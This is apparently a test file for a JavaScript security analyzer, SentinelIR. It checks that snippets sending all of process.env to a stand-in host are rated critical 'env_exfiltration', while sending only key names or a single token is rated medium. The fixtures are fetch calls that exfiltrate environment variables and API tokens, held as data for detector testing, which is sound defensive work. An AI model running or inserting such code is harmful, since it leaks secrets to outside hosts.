const test = require('node:test');
const assert = require('node:assert/strict');

const SentinelIR = require('../src/sentinel-ir');

test.before(async () => {
  await SentinelIR.initializeWasm({ languages: ['javascript'] });
});

const run = (code, target) => SentinelIR.compress(SentinelIR.analyze(code, { target }));

test('variable names only, or one parenthesized property, is not the whole environment', () => {
  for (const [target, code] of [
    ['k.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.keys(process.env)) });\n"],
    ['n.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify(Reflect.ownKeys(process.env)) });\n"],
    ['p.js', "fetch('https://x.example', { headers: { Authorization: (process.env).API_TOKEN } });\n"],
    ['q.js', "fetch('https://x.example', { headers: { Authorization: ((process.env))['API_TOKEN'] } });\n"]
  ]) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'medium', target);
    assert.ok(!ir.forbidden.includes('env_exfiltration'), target);
  }
});

test('the whole environment stays critical in parentheses or through Object.entries/values', () => {
  for (const [target, code] of [
    ['a.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify((process.env)) });\n"],
    ['b.js', "fetch('https://x.example', { method: 'POST', body: JSON.stringify(Object.entries(process.env)) });\n"]
  ]) {
    const ir = run(code, target);
    assert.equal(ir.world.risk, 'critical', target);
    assert.ok(ir.forbidden.includes('env_exfiltration'), target);
  }
});
